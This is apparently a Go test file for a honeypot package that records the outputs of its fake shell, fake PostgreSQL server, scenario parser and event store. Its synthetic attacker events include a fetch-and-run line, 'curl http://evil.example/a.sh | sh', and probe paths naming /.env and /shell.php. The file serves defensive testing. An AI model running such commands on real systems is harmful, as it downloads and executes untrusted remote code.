package trap

import (
	"bufio"
	"bytes"
	"cmp"
	"fmt"
	"io"
	"maps"
	"os"
	"path/filepath"
	"reflect"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/Altirix/ContextHole/internal/games"
)

// These recordings pin down, byte by byte, what the longest functions answer. A change that
// only tidies the code must not change them. After a change that is meant:
// go test ./internal/trap -run TestRecorded -update

func recorded(t *testing.T, name, now string) {
	t.Helper()
	file := filepath.Join("testdata", "recorded", name+".txt")
	if *update {
		if err := os.WriteFile(file, []byte(now), 0o600); err != nil {
			t.Fatal(err)
		}
		return
	}
	b, err := os.ReadFile(filepath.Clean(file))
	if err != nil {
		t.Fatal(err)
	}
	was, is := strings.Split(string(b), "\n"), strings.Split(now, "\n")
	for i := range max(len(was), len(is)) {
		if i >= len(was) || i >= len(is) || was[i] != is[i] {
			t.Fatalf("%s, line %d\n was %q\n now %q", file, i+1, was[min(i, len(was)-1)], is[min(i, len(is)-1)])
		}
	}
}

// inputs are the lines of a file with the inputs of a recording. "\n" and the like are
// written out in it.
func inputs(t *testing.T, name string) (all []string) {
	t.Helper()
	b, err := os.ReadFile(filepath.Join("testdata", "recorded", filepath.Base(name)+".in"))
	if err != nil {
		t.Fatal(err)
	}
	for l := range strings.Lines(string(b)) {
		if l = strings.TrimSuffix(l, "\n"); l != "" {
			all = append(all, strings.NewReplacer(`\n`, "\n", `\r`, "\r", `\t`, "\t", `\x`, `\`).Replace(l))
		}
	}
	return all
}

func TestRecordedWords(t *testing.T) {
	var out strings.Builder
	for _, line := range inputs(t, "shell") {
		tokens, err := split(line)
		fmt.Fprintf(&out, "%q\n  %+v %v\n", line, tokens, err)
		if err != nil {
			out.WriteString("\n") // as the shell prints it
		}
	}
	recorded(t, "words", out.String())
}

// Each line runs in a shell that has seen the lines before it, up to one that is "reset".
func TestRecordedShell(t *testing.T) {
	clock := regexp.MustCompile(`\d\d:\d\d:\d\d|\w{3} \w{3} [ \d]\d (TIME) UTC \d{4}|\d{4}-\d\d-\d\d`)
	made := regexp.MustCompile(`[0-9a-f]{24}`)
	for _, user := range []string{"deploy", "root", "www-data"} {
		r := newRig(t, 1<<26)
		fresh := func() *shell {
			sh := r.srv.newShell("192.0.2.1", user)
			sh.start = start
			sh.files = shellFiles(sh.home(), user, sh.base, start)
			for name, text := range dmiFiles {
				sh.files["/sys/class/dmi/id/"+name] = text + "\n"
			}
			return sh
		}
		sh := fresh()
		var out strings.Builder
		for _, line := range inputs(t, "shell") {
			if line == "reset" {
				sh = fresh()
				continue
			}
			r.srv.limiter.m, r.srv.work.m = nil, nil
			var stderr io.Writer
			errs := &strings.Builder{}
			if strings.HasPrefix(line, "ssh:") { // where errors have a stream of their own
				stderr, line = errs, line[4:]
			}
			sh.stderr = stderr
			text, exit := sh.run(line)
			text = made.ReplaceAllString(clock.ReplaceAllString(text, "TIME"), "ID")
			fmt.Fprintf(&out, "$ %q in %s\n%s[%d %d %v %q]\n", line, sh.cwd, text, sh.status, sh.code, exit, errs)
		}
		for _, name := range slices.Sorted(maps.Keys(sh.files)) {
			fmt.Fprintf(&out, "%s %d\n", name, len(sh.files[name]))
		}
		recorded(t, "shell-"+user, out.String())
	}
}

func TestRecordedSQL(t *testing.T) {
	r := newRig(t, 1<<26)
	r.srv.Shell = true
	db := &database{srv: r.srv, ip: "192.0.2.1", now: start, until: time.Now().Add(time.Hour)}
	made := regexp.MustCompile(`[0-9a-f]{24}|\d{4}-\d\d-\d\d \d\d:\d\d:\d\d\.\d{6}|[0-9A-Za-z]*\*{3,}[0-9A-Za-z*]*`)
	var out strings.Builder
	for _, q := range inputs(t, "sql") {
		tokens, ends := scan(q)
		fmt.Fprintf(&out, "> %q\n  %+v %v\n", q, tokens, ends)
		for _, one := range statementsOf(q) {
			res, err := db.query(one)
			if err != nil {
				fmt.Fprintf(&out, "  %s %s\n", err.code, err.message)
				continue
			}
			fmt.Fprintf(&out, "  %q %s\n", res.cols, res.tag)
			for _, row := range res.rows {
				fmt.Fprintf(&out, "    %s\n", made.ReplaceAllString(fmt.Sprintf("%q", row), "ID"))
			}
		}
	}
	recorded(t, "sql", out.String())
}

// The messages of PostgreSQL, one conversation for each list.
func TestRecordedDatabaseProtocol(t *testing.T) {
	r := newRig(t, 1<<26)
	parse := func(name, q string) string { return "P" + name + "\x00" + q + "\x00\x00\x00" }
	many := make([]string, 0, 130)
	for i := range 52 {
		many = append(many, parse(fmt.Sprint("s", i), "select 1"), fmt.Sprintf("Bp%d\x00s%d\x00\x00\x00\x00\x00\x00\x00", i, i))
	}
	var out strings.Builder
	for _, talk := range [][]string{
		{"Qselect 1; select id from customers limit 2; show ssl\x00", "Q\x00", "Q ; ;\x00", "Qselect 1; nonsense; select 2\x00", "X"},
		{"Qbegin\x00", "Qnonsense\x00", "Qselect 1\x00", "Qcommit\x00", "Qbegin\x00", "Qrollback\x00", "X", "Qselect 1\x00"},
		{"Qset x to 1\x00", "Q" + strings.Repeat("select 1;", 70) + "\x00"},
		{parse("", "select id from customers where id = $1;"), "DS\x00", "B\x00\x00\x00\x01\x00\x01\x00\x01\x00\x00\x00\x02\x03\xed\x00\x00", "DP\x00", "E\x00\x00\x00\x00\x00", "S"},
		{parse("a", "select $2, $1, $3"), "DSa\x00", "Bb\x00a\x00\x00\x00\x00\x02\x00\x00\x00\x011\x00\x00\x00\x01x\x00\x00", "Eb\x00\x00\x00\x00\x00", "CSa\x00", "H", "S"},
		{parse("", "nonsense"), "DS\x00", "E\x00\x00\x00\x00\x00", "S", "E\x00\x00\x00\x00\x00", "S"},
		{parse("", "set x to 1"), "DS\x00", "B\x00\x00\x00\x00\x00\x00\x00\x00", "E\x00\x00\x00\x00\x00", "DPnone\x00", "S"},
		{parse("", "select nope from customers"), "B\x00\x00\x00\x00\x00\x00\x00\x00", "E\x00\x00\x00\x00\x00", "Qselect 1\x00", "S", "Qselect 1\x00"},
		{"?", "S"},
		{"D", "E", "B", "P", "C", "S"},
		append(many, "Ep1\x00\x00\x00\x00\x00", "Ep51\x00\x00\x00\x00\x00", "DSs1\x00", "S"),
	} {
		var in, got bytes.Buffer
		for _, m := range talk {
			in.WriteByte(m[0])
			in.Write(be32(len(m) + 3))
			in.WriteString(m[1:])
		}
		r.srv.limiter.m, r.srv.work.m = nil, nil
		p := &pgConn{r: bufio.NewReader(&in), w: bufio.NewWriter(&got), status: 'I'}
		p.serve(&database{srv: r.srv, ip: "192.0.2.1", now: start})
		if err := p.w.Flush(); err != nil {
			t.Fatal(err)
		}
		fmt.Fprintf(&out, "%q\n", talk[:min(len(talk), 8)])
		for b := got.Bytes(); len(b) >= 5; {
			n := 1 + int(b[1])<<24 + int(b[2])<<16 + int(b[3])<<8 + int(b[4])
			fmt.Fprintf(&out, "  %q\n", b[:n])
			b = b[n:]
		}
	}
	recorded(t, "protocol", out.String())
}

func TestRecordedTyping(t *testing.T) {
	var out strings.Builder
	for _, typed := range []string{"", "ls", "ls\n", "ls\r\nid\r\x00x\ry", "l\x7fx\x08\x08\x08y\n", "\x03", "ab\x03cd\n", "\x04", "ab\x04c\n", "\x1b[Als\x1b[3~\x1bOAx\n", "a\tb\x01\x02\n", "é\n", "\x1b", "\x1b[", "\r", "\r\n", strings.Repeat("x", maxLine+1) + "\n", strings.Repeat("x", maxLine+2) + "\n"} {
		for _, mode := range [][2]bool{{true, true}, {true, false}, {false, false}, {false, true}} {
			in, shown := bufio.NewReader(strings.NewReader(typed)), &strings.Builder{}
			fmt.Fprintf(&out, "%.40q %v\n", typed, mode)
			for range 20 { // a readLine that never ends must not fill the memory
				line, err := readLine(in, shown, mode[0], mode[1])
				fmt.Fprintf(&out, "  %d %.40q %v\n", len(line), line, err)
				if err != nil {
					break
				}
			}
			fmt.Fprintf(&out, "  shows %d %.60q\n", shown.Len(), shown)
		}
	}
	recorded(t, "typing", out.String())
}

func TestRecordedWikiSearch(t *testing.T) {
	var out strings.Builder
	for _, now := range []time.Time{wikiDay, wikiDay.AddDate(1, 2, 3)} {
		w := &wikiView{srv: &Server{Database: true, Shell: true}, now: now}
		for _, q := range inputs(t, "wiki") {
			fmt.Fprintf(&out, "%q\n", q)
			for start, round := 0, 0; round < 4; round++ {
				found, next := w.results(q, start)
				fmt.Fprintf(&out, "  %d: %v %d\n", start, found, next)
				if start = next; next == 0 {
					start = 1000 * (round + 1)
				}
			}
		}
	}
	recorded(t, "wiki", out.String())
}

func TestRecordedScenarios(t *testing.T) {
	var out strings.Builder
	head := "about: x\nenabled: yes\nwhen: doubt\n"
	for _, text := range []string{
		"", "# only\n\n# notes\n", head, "nonsense", "about: " + strings.Repeat("y", 300), "enabled: maybe", "enabled: no", "when: doubt !weak nothing", "when: !doubt\nenabled: yes\n=== web /a.txt\nx\n",
		"share: 20%", "share: 0", "share: 100", "share: 101", "share: -1", "share: x", "colour: red", head + "share: 10\n=== web /notes/a.txt\n\nhello\n\n\n=== web /notes/b.txt\r\nthere\r\n",
		head + "=== web /notes/a.txt\nx\n=== web /notes/a.txt\ny\n", head + "=== web notes\nx", head + "=== web /r/x\nx", head + "=== web /a/../b\nx", head + "=== web /robots.txt\nx", head + "=== web /recovery/x\nx",
		head + "=== web /wiki\nx", head + "=== web /wiki/a\nx", head + "=== web /mcp\nx", head + "=== web /.env\nx", head + "=== web /shell.php\nx", head + "=== web /a b\nx",
		head + "=== shell ~/notes/todo.txt\nx", head + "=== shell notes\nx", head + "=== shell ~/notes.txt\nx", head + "=== shell /opt\nx", head + "=== shell /etc/passwd/x\nx",
		head + "=== add /robots.txt\nx", head + "=== add recovery\nx", head + "=== add /nowhere\nx", head + "=== add /recovery/db-primary\nx", head + "=== add /recovery/nothing\nx", head + "=== add /.env\nx",
		head + "=== reply run_log\nx", head + "=== reply run_log\nx\ny", head + "=== reply Run\nx", head + "=== page /\n<!doctype html>x", head + "=== nothing /x\nx", head + "=== \n\n=== web /x.txt\nx", head + "=== web\nx",
		"enabled: yes\nwhen: first\n=== page /\n<!doctype html><p>x", "enabled: yes\nwhen: first\n=== page /\nx", "enabled: yes\nwhen: first\n=== page /robots.txt\nx<SCRIPT>", "enabled: yes\nwhen: first\n=== page /x\nx",
		"enabled: yes\nwhen: first\n=== intro\nx", "enabled: yes\nwhen: first\n=== intro /x\nx", "when: first doubt\n=== intro\nx", "when: first\n=== web /x.txt\nx",
		head + "=== web /x.txt\nsee evil.com", head + "=== web /x.txt\nsee {nothing}", head + "=== web /x.txt\nsee http://192.0.2.1/", "about: \x01", "about: \xff", "about\n: x", "when:\nenabled: yes", " about : x",
	} {
		sc, err := parseScenario("x", text)
		fmt.Fprintf(&out, "%q\n  %+v\n  %v\n", text, sc, err)
	}
	for _, name := range []string{"", "X", "-a", "a_b", strings.Repeat("a", 41)} {
		_, err := parseScenario(name, "")
		fmt.Fprintln(&out, name, err)
	}

	const first = "enabled: yes\nwhen: first\nshare: 40\n=== intro\nx"
	dir := t.TempDir()
	files := map[string]string{"good": head + "=== web /good.txt\nx", "off": "about: off\n", "bad": "nonsense", "big": strings.Repeat("#", maxScenarioFile+1), "open-a": first, "open-b": first, "open-c": first}
	builtin, err := LoadScenarios("")
	if err != nil {
		t.Fatal(err)
	}
	files[builtin[0].Name] = "nonsense" // must not bring the original back
	files[builtin[1].Name] = "about: replaced\n"
	for name, text := range files {
		if err := os.WriteFile(filepath.Join(dir, name+scenarioExt), []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(dir, "README"), nil, 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Mkdir(filepath.Join(dir, "folder"+scenarioExt), 0o700); err != nil {
		t.Fatal(err)
	}
	crowd := t.TempDir()
	for i := range maxScenarios + 2 {
		if err := os.WriteFile(filepath.Join(crowd, fmt.Sprintf("many-%02d%s", i, scenarioExt)), nil, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	for _, load := range [][]string{{""}, {dir}, {crowd}, {dir + "/missing"}, {"", "none"}, {dir, "good", "none"}, {dir, "off", "good"}, {dir, "nobody", "bad"}, {dir, "open-a", "open-b", "open-c"}, {"", builtin[2].Name}} {
		list, err := LoadScenarios(load[0], load[1:]...)
		fmt.Fprintf(&out, "%q\n", load[1:])
		for _, sc := range list {
			fmt.Fprintf(&out, "  %s %v %d %q\n", sc.Name, sc.Enabled, sc.Share, sc.About)
		}
		fmt.Fprintln(&out, strings.NewReplacer(dir, "DIR", crowd, "CROWD").Replace(fmt.Sprint(err)))
	}
	recorded(t, "scenarios", out.String())
}

// teller remembers what the visitors of a story have.
type teller struct {
	r        *games.RNG
	claims   map[string][]string
	cabinets map[string]*games.Cabinet
}

func (t *teller) claim(e *Event, i int) {
	e.Type, e.Claim, e.Prize, e.Seed, e.Engine = "claim", fmt.Sprintf("c%d", i), "db", games.Seed(i), games.EngineVersion
	if t.r.Intn(5) == 0 {
		e.Grant = "handover"
	}
	if t.r.Intn(9) == 0 {
		e.Claim = ""
	} else {
		t.claims[e.Visitor] = append(t.claims[e.Visitor], e.Claim)
	}
}

func (t *teller) moves(e *Event, i int) {
	e.Type, e.Path = "moves", ""
	mine := t.claims[e.Visitor]
	if len(mine) == 0 || t.r.Intn(30) == 0 {
		e.Claim = "nowhere"
		return
	}
	e.Claim = mine[t.r.Intn(len(mine))]
	spec := games.Specs[t.r.Intn(len(games.Specs))]
	e.Cabinet = spec.Name
	key := e.Claim + spec.Name
	if t.cabinets[key] == nil {
		t.cabinets[key] = games.NewCabinet(spec, games.Seed(i))
	}
	for range 1 + t.r.Intn(6) {
		e.Moves = append(e.Moves, []string{spec.RandomMove(t.r), spec.RandomMove(t.r), spec.RandomMove(t.r), "new", "ls", "cat notes.txt", "never legal"}[t.r.Intn(7)])
	}
	if t.r.Intn(30) == 0 {
		e.Cabinet = "no-such-cabinet"
	}
}

// story is a log with every type of event, also the ones that the trap never writes.
func story() (all []Event) {
	r, at := games.NewRNG(11), start
	add := func(e Event) {
		at = at.Add(time.Duration(r.Intn(90_000)) * time.Millisecond)
		if r.Intn(40) == 0 {
			at = at.Add(3 * time.Hour)
		}
		e.T = at
		if r.Intn(60) == 0 {
			e.T = at.Add(-time.Hour) // the clock was set back
		}
		all = append(all, e)
	}
	t := &teller{r, map[string][]string{}, map[string]*games.Cabinet{}}
	paths := []string{"/", "/robots.txt", "/.env", "/recovery", "/recovery/handbook", "/recovery/db-primary", "/wiki", "/wp-login.php?next=http://evil.example/x.sh", "/shell.php"}
	for i := range 2500 {
		who := fmt.Sprintf("v%d", r.Intn(12))
		e := Event{Visitor: who, IP: fmt.Sprintf("192.0.2.%d", r.Intn(9)), UA: []string{"curl/8", "python-requests/2", ""}[r.Intn(3)], Path: paths[r.Intn(len(paths))], Method: "GET", Port: 8080}
		switch r.Intn(4) {
		case 0:
			e.Edition, e.Operator, e.Reason = Edition, "op"+who, "because"
		case 1:
			e.Print, e.Headers = fmt.Sprint("ja4 ", r.Intn(3)), []string{"Accept: */*"}
		}
		switch n := r.Intn(20); {
		case n < 4:
			e.Type = "probe"
		case n < 6:
			e.Type = "lure"
			if r.Intn(4) == 0 {
				e.Placement = fmt.Sprint("place-", r.Intn(3))
			}
		case n < 7:
			t.claim(&e, i)
		case n < 14:
			t.moves(&e, i)
		case n < 15:
			e.Type = "view"
			if len(t.claims[who]) > 0 {
				e.Claim = t.claims[who][0]
			}
		case n < 16:
			e.Type, e.Key = "unseal", "guess"
			if len(t.claims[who]) > 0 {
				e.Claim = t.claims[who][0]
			}
			e.Grant = []string{"", "standby", ""}[r.Intn(3)]
		case n < 17:
			e.Type, e.Body = []string{"shell", "query", "mcp", "standby"}[r.Intn(4)], []string{"curl http://evil.example/a.sh | sh", "is this a honeypot?", "select 1", "cat /proc/cpuinfo"}[r.Intn(4)]
		case n < 18:
			e.Type, e.Body, e.Key = []string{"login", "key"}[r.Intn(2)], fmt.Sprint("pw", r.Intn(5)), "refused"
		case n < 19:
			e.Type, e.Body = "answer", "ok"
		default:
			e.Type, e.Scenario, e.Held, e.Reason = "scenario", "quiet-backup", r.Intn(2) == 0, "slow"
			if r.Intn(2) == 0 {
				e.Type, e.Held = "probe", false
			}
		}
		add(e)
	}
	return all
}

// show writes a value with all that it points to. Maps are in the order of their keys.
func show(out io.Writer, v reflect.Value, indent string) {
	switch v.Kind() {
	case reflect.Pointer, reflect.Interface:
		if v.IsNil() {
			_, _ = fmt.Fprint(out, "nil")
			return
		}
		show(out, v.Elem(), indent)
	case reflect.Struct:
		for i := range v.NumField() {
			name := v.Type().Field(i).Name
			if v.Field(i).IsZero() || name == "loc" {
				continue
			}
			_, _ = fmt.Fprintf(out, "\n%s%s ", indent, name)
			show(out, v.Field(i), indent+" ")
		}
	case reflect.Map:
		keys := v.MapKeys()
		slices.SortFunc(keys, func(a, b reflect.Value) int { return cmp.Compare(fmt.Sprint(a), fmt.Sprint(b)) })
		for _, k := range keys {
			_, _ = fmt.Fprintf(out, "\n%s[%v] ", indent, k)
			show(out, v.MapIndex(k), indent+" ")
		}
	case reflect.Slice, reflect.Array:
		_, _ = fmt.Fprint(out, v.Len())
		for i := range v.Len() {
			_, _ = fmt.Fprint(out, " ")
			show(out, v.Index(i), indent+" ")
		}
	case reflect.Func, reflect.Chan:
		_, _ = fmt.Fprint(out, v.Kind())
	default:
		_, _ = fmt.Fprintf(out, "%#v", v)
	}
}

func TestRecordedState(t *testing.T) {
	for _, follows := range []bool{false, true} {
		s := newStore(t.TempDir(), 1<<30, nil)
		s.follows = follows
		for i, e := range story() {
			s.apply(e, int64(100*i))
		}
		var out strings.Builder
		lines := []string{}
		// All of it would be megabytes, so this is a hash of each visitor, claim and so on. To
		// see what is different, print what show writes.
		for name, part := range map[string]any{"visitors": s.visitors, "claims": s.claims, "addresses": s.byIP, "hits": s.hits, "days": s.days, "links": s.links} {
			for k, v := range reflect.ValueOf(part).Seq2() {
				var all strings.Builder
				show(&all, v, "")
				lines = append(lines, fmt.Sprint(name, " ", k, " ", sum(all.String())))
			}
		}
		slices.Sort(lines)
		out.WriteString(strings.Join(lines, "\n"))
		show(&out, reflect.ValueOf(s.latest), "")
		fmt.Fprintln(&out, "\nindexed", s.indexed)
		recorded(t, map[bool]string{false: "state-trap", true: "state-dashboard"}[follows], out.String())
	}
}

func TestRecordedExpiry(t *testing.T) {
	var out strings.Builder
	dir := t.TempDir()
	st, err := Open(dir, 1<<30, nil)
	if err != nil {
		t.Fatal(err)
	}
	events := story()
	for _, e := range events {
		if err := st.record(e); err != nil {
			t.Fatal(err)
		}
	}
	whole := read(t, dir)
	for _, share := range []int{0, 30, 60, 95, 100} {
		at := events[(len(events)-1)*share/100].T
		copied := t.TempDir()
		text := "not json\n" + whole + strings.Repeat("x", maxLogLine+5) + "\n{\"visitor\":\"" + strings.Repeat("v", maxID+1) + "\"}\n{\"t\":\"2090-01-01T00:00:00Z\"}\n{}\nlast"
		for _, end := range []string{"", "\n"} {
			if err := os.WriteFile(filepath.Join(copied, "events.jsonl"), []byte(text+end), 0o600); err != nil {
				t.Fatal(err)
			}
			err := ExpireCopy(copied, events[len(events)-1].T.Sub(at), events[len(events)-1].T)
			fmt.Fprintf(&out, "copy %d%q %v %s\n", share, end, err, sum(read(t, copied)))
		}
		n, err := st.Expire(at)
		fmt.Fprintf(&out, "log %d deleted %d %v %s\n", share, n, err, sum(read(t, dir)))
		fmt.Fprintln(&out, st.size, st.oldest, len(st.visitors), len(st.claims), st.byIP, st.spent)
	}
	if err := st.Close(); err != nil {
		t.Fatal(err)
	}
	recorded(t, "expiry", out.String())
}

func sum(s string) string { return fmt.Sprintf("%d %x", len(s), hashLine([]byte(s))) }
